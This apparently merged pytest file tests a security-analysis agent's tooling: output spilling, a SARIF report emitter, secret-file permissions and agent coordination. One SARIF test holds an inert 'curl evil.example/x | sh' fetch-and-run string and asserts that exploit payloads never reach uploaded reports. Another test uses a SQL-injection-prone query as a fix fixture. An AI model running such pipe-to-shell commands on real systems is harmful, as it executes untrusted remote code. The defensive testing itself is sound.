async def test_bound_and_store_small_output_not_spilled() -> None:
    written: dict[str, str] = {}

    async def writer(output_id: str, text: str) -> str | None:
        written[output_id] = text
        return f"{WORKSPACE_SPILL_DIR}/{output_id}.txt"

    configure_spill_writer(writer)
    text = "just a few lines\nsecond line"
    assert await bound_and_store(text, max_lines=100, max_bytes=10_000) == text
    assert written == {}


@_merge_pytest.mark.usefixtures('_clear_spill_writer')
async def test_bound_and_store_spills_full_output_to_workspace() -> None:
    written: dict[str, str] = {}

    async def writer(output_id: str, text: str) -> str | None:
        written[output_id] = text
        return f"{WORKSPACE_SPILL_DIR}/{output_id}.txt"

    configure_spill_writer(writer)
    text = "\n".join(f"secret-line-{i}" for i in range(1000))
    bounded = await bound_and_store(text, max_lines=10, max_bytes=1_000_000)

    assert WORKSPACE_SPILL_DIR in bounded
    assert "exec_command" in bounded
    assert "read_tool_output" not in bounded
    assert len(bounded.encode("utf-8")) <= 1_000_000
    assert list(written.values()) == [text]
    stored = next(iter(written.values()))
    assert stored.splitlines() == text.splitlines()
    # A buried line elided from the preview is still present in the spilled file.
    assert "secret-line-500" not in bounded
    assert "secret-line-500" in stored


@_merge_pytest.mark.usefixtures('_clear_spill_writer')
async def test_workspace_notice_carries_the_returned_path() -> None:
    async def writer(output_id: str, _text: str) -> str | None:
        return f"{WORKSPACE_SPILL_DIR}/{output_id}.txt"

    configure_spill_writer(writer)
    text = "\n".join(f"line-{i}" for i in range(1000))
    bounded = await bound_and_store(text, max_lines=10, max_bytes=1_000_000)

    match = re.search(rf"{re.escape(WORKSPACE_SPILL_DIR)}/([0-9a-f]{{32}})\.txt", bounded)
    assert match is not None, bounded


@_merge_pytest.mark.usefixtures('_clear_spill_writer')
async def test_no_writer_degrades_to_plain_preview() -> None:
    text = "\n".join(f"line-{i}" for i in range(1000))
    bounded = await bound_and_store(text, max_lines=10, max_bytes=1_000_000)

    assert "truncated" in bounded
    assert WORKSPACE_SPILL_DIR not in bounded
    assert "read_tool_output" not in bounded
    assert len(bounded.encode("utf-8")) <= 1_000_000


@_merge_pytest.mark.usefixtures('_clear_spill_writer')
async def test_writer_failure_degrades_to_plain_preview() -> None:
    async def failing_writer(_output_id: str, _text: str) -> str | None:
        return None

    configure_spill_writer(failing_writer)
    text = "\n".join(f"line-{i}" for i in range(1000))
    bounded = await bound_and_store(text, max_lines=10, max_bytes=1_000_000)

    assert "truncated" in bounded
    assert WORKSPACE_SPILL_DIR not in bounded
    assert len(bounded.encode("utf-8")) <= 1_000_000


@_merge_pytest.mark.usefixtures('_clear_spill_writer')
async def test_workspace_preview_honours_byte_budget() -> None:
    # The workspace notice is longer than a plain notice; the preview reserves for it.
    async def writer(output_id: str, _text: str) -> str | None:
        return f"{WORKSPACE_SPILL_DIR}/{output_id}.txt"

    configure_spill_writer(writer)
    text = "\n".join("x" * 500 for _ in range(200))
    bounded = await bound_and_store(text, max_lines=2_000, max_bytes=2_000)

    assert WORKSPACE_SPILL_DIR in bounded
    assert len(bounded.encode("utf-8")) <= 2_000


# ============================================================================
# merged from test_sarif__secret_files.py
# ============================================================================
# ============================================================================
# merged from test_sarif.py
# ============================================================================
"""Tests for the SARIF 2.1.0 emitter in security_analyzer.agent_engine.report.sarif."""


from typing import TYPE_CHECKING  # noqa: E402

from security_analyzer.agent_engine.report.sarif import write_sarif  # noqa: E402

if TYPE_CHECKING:
    from pathlib import Path


def _read(run_dir: Path) -> dict[str, Any]:
    doc = json.loads((run_dir / "findings.sarif").read_text(encoding="utf-8"))
    assert isinstance(doc, dict)
    return doc


def _finding(**overrides: Any) -> dict[str, Any]:
    base: dict[str, Any] = {
        "id": "vuln-0001",
        "title": "SQL Injection in get_user",
        "severity": "critical",
        "cwe": "CWE-89",
        "timestamp": "2026-07-02 10:00:00 UTC",
        "code_locations": [{"file": "app.py", "start_line": 4}],
    }
    base.update(overrides)
    return base


def test_write_sarif_basic_shape(tmp_path: Path) -> None:
    write_sarif(tmp_path, [_finding()])
    doc = _read(tmp_path)

    assert doc["version"] == "2.1.0"
    assert "2.1.0" in doc["$schema"]
    run = doc["runs"][0]
    assert run["tool"]["driver"]["name"] == "RIFTAVYR Agent"
    assert len(run["results"]) == 1
    loc = run["results"][0]["locations"][0]["physicalLocation"]
    assert loc["artifactLocation"]["uri"] == "app.py"
    assert loc["region"]["startLine"] == 4


def test_write_sarif_always_emits_for_zero_findings(tmp_path: Path) -> None:
    # A clean run must still write an (empty) document so a SARIF consumer can
    # auto-resolve alerts that are absent from the new submission.
    out = write_sarif(tmp_path, [])
    assert out.exists()
    doc = _read(tmp_path)
    assert doc["version"] == "2.1.0"
    assert doc["runs"][0]["results"] == []


def test_write_sarif_tool_version_is_reported(tmp_path: Path) -> None:
    write_sarif(tmp_path, [_finding()], tool_version="9.9.9")
    assert _read(tmp_path)["runs"][0]["tool"]["driver"]["version"] == "9.9.9"


def test_write_sarif_locationless_finding_is_anchored_not_dropped(tmp_path: Path) -> None:
    # A finding with no code location must still appear (anchored to a stable
    # fallback), never be silently dropped from the report.
    write_sarif(tmp_path, [_finding(id="vuln-0002", code_locations=None)])
    results = _read(tmp_path)["runs"][0]["results"]
    assert len(results) == 1
    uri = results[0]["locations"][0]["physicalLocation"]["artifactLocation"]["uri"]
    assert uri == "SECURITY.md"


def test_write_sarif_fingerprint_stable_across_title_rewording(tmp_path: Path) -> None:
    # The same finding at the same location with a reworded title must keep the
    # same partialFingerprints, so a re-scan doesn't churn code-scanning alerts.
    a = tmp_path / "a"
    b = tmp_path / "b"
    a.mkdir()
    b.mkdir()
    write_sarif(a, [_finding(title="SQL Injection in get_user")])
    write_sarif(b, [_finding(title="SQLi via string-formatted query in get_user")])

    fp_a = _read(a)["runs"][0]["results"][0]["partialFingerprints"]
    fp_b = _read(b)["runs"][0]["results"][0]["partialFingerprints"]
    assert fp_a == fp_b


def test_write_sarif_distinct_findings_get_distinct_fingerprints(tmp_path: Path) -> None:
    write_sarif(
        tmp_path,
        [
            _finding(
                id="vuln-0001", cwe="CWE-89", code_locations=[{"file": "app.py", "start_line": 4}]
            ),
            _finding(
                id="vuln-0002", cwe="CWE-78", code_locations=[{"file": "cmd.py", "start_line": 4}]
            ),
        ],
    )
    results = _read(tmp_path)["runs"][0]["results"]
    assert len(results) == 2
    fps = {json.dumps(r["partialFingerprints"], sort_keys=True) for r in results}
    assert len(fps) == 2


def test_write_sarif_never_embeds_poc_script(tmp_path: Path) -> None:
    # SARIF is written for external upload; the weaponized exploit body must
    # never appear in it. Only a presence flag + the description are surfaced.
    # NOTE: `marker` is an inert string literal (a stand-in for an exploit
    # payload) that this test asserts is ABSENT from the output — it is never
    # executed, parsed, or run as code.
    marker = "EXPLOIT-PAYLOAD-MARKER curl evil.example/x | sh"
    write_sarif(
        tmp_path,
        [
            _finding(
                poc_description="Send a crafted request to trigger the sink.",
                poc_script_code=marker,
            )
        ],
    )
    raw = (tmp_path / "findings.sarif").read_text(encoding="utf-8")
    assert marker not in raw
    assert "EXPLOIT-PAYLOAD-MARKER" not in raw

    poc = _read(tmp_path)["runs"][0]["results"][0]["properties"]["riftavyr_agent"]["poc"]
    assert poc["script_available"] is True
    assert "script" not in poc
    assert poc["description"] == "Send a crafted request to trigger the sink."


def test_write_sarif_builds_fixes_from_code_location_fix_pairs(tmp_path: Path) -> None:
    # A code location carrying fix_before/fix_after must surface as a SARIF
    # fix (artifactChange/replacement) so consumers can offer a one-click fix.
    write_sarif(
        tmp_path,
        [
            _finding(
                remediation_steps="Use a parameterized query.",
                code_locations=[
                    {
                        "file": "app.py",
                        "start_line": 4,
                        "end_line": 4,
                        "fix_before": 'query = "SELECT * FROM u WHERE id=" + uid',
                        "fix_after": 'query = "SELECT * FROM u WHERE id=%s"',
                    }
                ],
            )
        ],
    )
    result = _read(tmp_path)["runs"][0]["results"][0]
    fixes = result["fixes"]
    assert len(fixes) == 1
    change = fixes[0]["artifactChanges"][0]
    assert change["artifactLocation"]["uri"] == "app.py"
    replacement = change["replacements"][0]
    assert replacement["deletedRegion"]["startLine"] == 4
    assert replacement["insertedContent"]["text"] == 'query = "SELECT * FROM u WHERE id=%s"'


def test_write_sarif_omits_fixes_without_fix_pairs(tmp_path: Path) -> None:
    write_sarif(tmp_path, [_finding()])
    assert "fixes" not in _read(tmp_path)["runs"][0]["results"][0]


def test_write_sarif_adds_logical_location_for_endpoint(tmp_path: Path) -> None:
    # DAST findings hang off an endpoint; it must be preserved as a logical
    # location so the finding keeps an addressable anchor.
    write_sarif(tmp_path, [_finding(endpoint="GET /api/users/{id}")])
    locations = _read(tmp_path)["runs"][0]["results"][0]["locations"]
    logical = [
        entry
        for loc in locations
        for entry in loc.get("logicalLocations", [])
        if entry.get("kind") == "endpoint"
    ]
    assert logical == [{"fullyQualifiedName": "GET /api/users/{id}", "kind": "endpoint"}]


def test_write_sarif_synthetic_finding_falls_back_to_resource_logical_location(
    tmp_path: Path,
) -> None:
    # No code location and no endpoint: the target becomes a resource logical
    # location so a locationless finding still carries a meaningful anchor.
    write_sarif(
        tmp_path,
        [_finding(code_locations=None, endpoint=None, target="https://api.example.com")],
    )
    result = _read(tmp_path)["runs"][0]["results"][0]
    assert result["properties"]["synthetic_location"] is True
    logical = [
        entry
        for loc in result["locations"]
        for entry in loc.get("logicalLocations", [])
        if entry.get("kind") == "resource"
    ]
    assert logical == [{"fullyQualifiedName": "https://api.example.com", "kind": "resource"}]


def test_write_sarif_emits_version_control_provenance(tmp_path: Path) -> None:
    write_sarif(
        tmp_path,
        [_finding()],
        repository_context={
            "repositoryUri": "https://github.com/acme/widget",
            "repositoryFullName": "acme/widget",
            "commitSha": "abc123def456",
            "branch": "main",
            "ref": "refs/heads/main",
        },
    )
    run = _read(tmp_path)["runs"][0]
    assert run["automationDetails"] == {"id": "riftavyr_agent/acme/widget"}
    provenance = run["versionControlProvenance"][0]
    assert provenance == {
        "repositoryUri": "https://github.com/acme/widget",
        "revisionId": "abc123def456",
        "branch": "main",
    }
    assert run["properties"]["repository"] == "acme/widget"
    assert run["properties"]["commit_sha"] == "abc123def456"
    assert run["properties"]["ref"] == "refs/heads/main"


def test_write_sarif_omits_provenance_when_no_repository_context(tmp_path: Path) -> None:
    # DAST / URL scans have no VCS; provenance fields must be absent, not empty.
    write_sarif(tmp_path, [_finding()])
    run = _read(tmp_path)["runs"][0]
    assert "versionControlProvenance" not in run
    assert "automationDetails" not in run


def test_write_sarif_replaces_atomically_no_partial_on_reemit(tmp_path: Path) -> None:
    # A re-emit must land a complete document, never leave a stray temp file
    # or a truncated target alongside it.
    write_sarif(tmp_path, [_finding()])
    write_sarif(tmp_path, [_finding(), _finding(id="vuln-0002", cwe="CWE-78")])

    # Only the final artifact remains — no leftover .tmp siblings.
    leftovers = [p.name for p in tmp_path.iterdir() if p.name != "findings.sarif"]
    assert leftovers == []
    # And it parses as a complete document with both findings.
    assert len(_read(tmp_path)["runs"][0]["results"]) == 2


def _coverage(*entries: dict[str, Any], **overrides: Any) -> dict[str, Any]:
    doc: dict[str, Any] = {
        "entries": list(entries),
        "completeness": {"complete": True, "caveats": []},
    }
    doc.update(overrides)
    return doc


def _coverage_entry(**overrides: Any) -> dict[str, Any]:
    base: dict[str, Any] = {
        "surface": "POST /api/orders/{id}",
        "risk_area": "SQL injection",
        "outcome": "no_issue_found",
        "outcome_label": "No issue identified",
        "evidence": "14 parameters fuzzed; all queries parameterized.",
        "recorded_by": "injection-tester",
        "source": "agent_reported",
    }
    base.update(overrides)
    return base


def test_cleared_surface_becomes_a_passing_result(tmp_path: Path) -> None:
    """ "Tested and clean" is a SARIF pass, not an absent result."""
    write_sarif(tmp_path, [], coverage=_coverage(_coverage_entry()))
    results = _read(tmp_path)["runs"][0]["results"]

    assert len(results) == 1
    assert results[0]["kind"] == "pass"
    # SARIF requires level "none" on any result that is not a failure.
    assert results[0]["level"] == "none"
    assert "14 parameters fuzzed" in results[0]["message"]["text"]


def test_coverage_outcomes_map_to_their_sarif_kinds(tmp_path: Path) -> None:
    write_sarif(
        tmp_path,
        [],
        coverage=_coverage(
            _coverage_entry(outcome="ruled_out", risk_area="XSS"),
            _coverage_entry(outcome="not_applicable", risk_area="XXE"),
            _coverage_entry(outcome="needs_follow_up", risk_area="SSRF"),
        ),
    )
    kinds = [result["kind"] for result in _read(tmp_path)["runs"][0]["results"]]

    assert kinds == ["pass", "notApplicable", "open"]


def test_reported_coverage_is_not_duplicated_as_a_pass(tmp_path: Path) -> None:
    """A surface that produced a finding is already in results as a failure."""
    write_sarif(
        tmp_path,
        [_finding()],
        coverage=_coverage(_coverage_entry(outcome="reported")),
    )
    results = _read(tmp_path)["runs"][0]["results"]

    assert len(results) == 1
    assert results[0].get("kind", "fail") == "fail"


def test_coverage_results_declare_their_own_rules(tmp_path: Path) -> None:
    write_sarif(
        tmp_path,
        [_finding()],
        coverage=_coverage(
            _coverage_entry(risk_area="SQL injection"),
            _coverage_entry(risk_area="SQL injection", surface="GET /search"),
        ),
    )
    run = _read(tmp_path)["runs"][0]
    rules = run["tool"]["driver"]["rules"]
    coverage_rules = [rule for rule in rules if rule["id"].startswith("riftavyr-ai-coverage/")]

    # Both entries share one rule, and every result's ruleIndex resolves to it.
    assert len(coverage_rules) == 1
    assert coverage_rules[0]["defaultConfiguration"]["level"] == "none"
    for result in run["results"]:
        assert rules[result["ruleIndex"]]["id"] == result["ruleId"]


def test_incomplete_run_is_flagged_on_the_invocation(tmp_path: Path) -> None:
    """A scan cut short must not be indistinguishable from a clean one."""
    write_sarif(
        tmp_path,
        [],
        coverage=_coverage(
            _coverage_entry(),
            completeness={"complete": False, "caveats": ["Budget exhausted."]},
        ),
    )
    invocation = _read(tmp_path)["runs"][0]["invocations"][0]

    assert invocation["executionSuccessful"] is False
    assert invocation["toolExecutionNotifications"][0]["message"]["text"] == "Budget exhausted."


def test_complete_run_reports_a_successful_invocation(tmp_path: Path) -> None:
    write_sarif(tmp_path, [], coverage=_coverage(_coverage_entry()))
    invocation = _read(tmp_path)["runs"][0]["invocations"][0]

    assert invocation["executionSuccessful"] is True
    assert "toolExecutionNotifications" not in invocation


def test_calibration_metadata_survives_into_result_properties(tmp_path: Path) -> None:
    write_sarif(
        tmp_path,
        [
            _finding(
                confidence="medium",
                counterevidence="WAF blocks the naive payload.",
                confidence_rationale="Reproduced once out of three attempts.",
                severity_change_conditions="Critical if the WAF rule is removed.",
                fix_verification="Not retested.",
            )
        ],
    )
    riftavyr_agent = _read(tmp_path)["runs"][0]["results"][0]["properties"]["riftavyr_agent"]

    assert riftavyr_agent["confidence"] == "medium"
    assert riftavyr_agent["counterevidence"] == "WAF blocks the naive payload."
    assert riftavyr_agent["confidence_rationale"] == "Reproduced once out of three attempts."
    assert riftavyr_agent["severity_change_conditions"] == "Critical if the WAF rule is removed."
    assert riftavyr_agent["fix_verification"] == "Not retested."


# ============================================================================
# merged from test_secret_files.py
# ============================================================================
import stat  # noqa: E402
import sys  # noqa: E402

import pytest  # noqa: E402
from security_analyzer.agent_engine.utils.secret_files import SECRET_FILE_MODE, write_secret_text  # noqa: E402

if TYPE_CHECKING:
    from pathlib import Path as Path__m2


posix_only = pytest.mark.skipif(
    sys.platform == "win32", reason="POSIX permission bits are not modelled on Windows"
)


def test_content_round_trips(tmp_path: Path__m2) -> None:
    target = tmp_path / "nested" / "auth.json"
    payload = json.dumps({"token": "s3cret", "refresh": "r3fresh"})
    write_secret_text(target, payload)
    assert json.loads(target.read_text(encoding="utf-8"))["token"] == "s3cret"  # noqa: S105


@posix_only
def test_file_is_owner_only(tmp_path: Path__m2) -> None:
    target = tmp_path / "auth.json"
    write_secret_text(target, "{}")
    assert stat.S_IMODE(target.stat().st_mode) == SECRET_FILE_MODE


@posix_only
def test_a_permissive_umask_cannot_widen_the_file(tmp_path: Path__m2) -> None:
    previous = os.umask(0)
    try:
        target = tmp_path / "auth.json"
        write_secret_text(target, "{}")
        assert stat.S_IMODE(target.stat().st_mode) == SECRET_FILE_MODE
    finally:
        os.umask(previous)


@posix_only
def test_a_stale_temporary_does_not_leak_its_mode(tmp_path: Path__m2) -> None:
    target = tmp_path / "auth.json"
    stale = target.with_suffix(target.suffix + ".tmp")
    stale.write_text("leftover", encoding="utf-8")
    stale.chmod(0o666)

    write_secret_text(target, "{}")
    assert stat.S_IMODE(target.stat().st_mode) == SECRET_FILE_MODE


def test_overwriting_an_existing_record_keeps_it_restricted(tmp_path: Path__m2) -> None:
    target = tmp_path / "auth.json"
    write_secret_text(target, json.dumps({"v": 1}))
    write_secret_text(target, json.dumps({"v": 2}))
    assert json.loads(target.read_text(encoding="utf-8"))["v"] == 2
    if sys.platform != "win32":
        assert stat.S_IMODE(target.stat().st_mode) == SECRET_FILE_MODE


# ==========================================================================
# Source section 2/2: test_agent_graph_coordination__limits.py
# ==========================================================================
# ============================================================================
# merged from test_agent_graph_coordination.py
# ============================================================================
"""Tests for parent/child coordination once a non-interactive child has finished.

A non-interactive agent's loop returns after its terminal state, so nothing will
ever read a message sent to it afterwards. Messaging it must say so instead of
reporting delivery, waiting on it must return at once, and its completion report
must carry the ids of the reports it actually filed so the parent does not have
to go asking.
"""


from typing import TYPE_CHECKING  # noqa: E402

import pytest  # noqa: E402

pytest.importorskip("agents")
from agents.tool_context import ToolContext  # noqa: E402

if TYPE_CHECKING:
    from collections.abc import Iterator
    from pathlib import Path

































# --- send_message_to_agent -------------------------------------------------------



















































































# --- wait_for_agents -------------------------------------------------------------























































# --- agent_finish ----------------------------------------------------------------


@pytest.mark.asyncio
async def test_agent_finish_lists_the_reports_the_child_filed__2(report_state: ReportState) -> None:
    coordinator = await _graph(interactive=False)
    mine = report_state.add_vulnerability_report(
        title="IDOR on /api/audits", severity="high", agent_id="child", agent_name="Validator"
    )
    report_state.add_vulnerability_report(title="Root's own", severity="low", agent_id="root")

    result = await _call(
        agent_finish,
        coordinator,
        "child",
        {"result_summary": "confirmed", "findings": ["IDOR confirmed"]},
        parent_id="root",
    )

    assert list(result["filed_report_ids"]) == [mine]
    delivered = coordinator.runtimes["root"].mailbox
    assert len(delivered) == 1
    assert list(delivered[0]["filed_report_ids"]) == [mine]
    body = delivered[0]["content"]
    assert f"- {mine} [HIGH] IDOR on /api/audits" in body
    assert "Root's own" not in body
    outcome = delivered[0]["outcome"]
    assert outcome["status"] == "succeeded"
    assert list(outcome["finding_ids"]) == [mine]
    session_item = coordinator._message_to_session_item(delivered[0])
    assert "STRUCTURED AGENT OUTCOME" in session_item["content"]
    assert '"finding_ids"' in session_item["content"]




































# ============================================================================
# merged from test_agent_limits.py
# ============================================================================

from security_analyzer.agents import stage  # noqa: E402


def _ctx__2(config):
    return SimpleNamespace(config=config)


def test_budget_reserve_is_clamped() -> None:
    assert "budget_reserve_fraction" not in stage._limits(
        _ctx__2({"agent_limits": {"budget_reserve_fraction": 0.99}})
    )
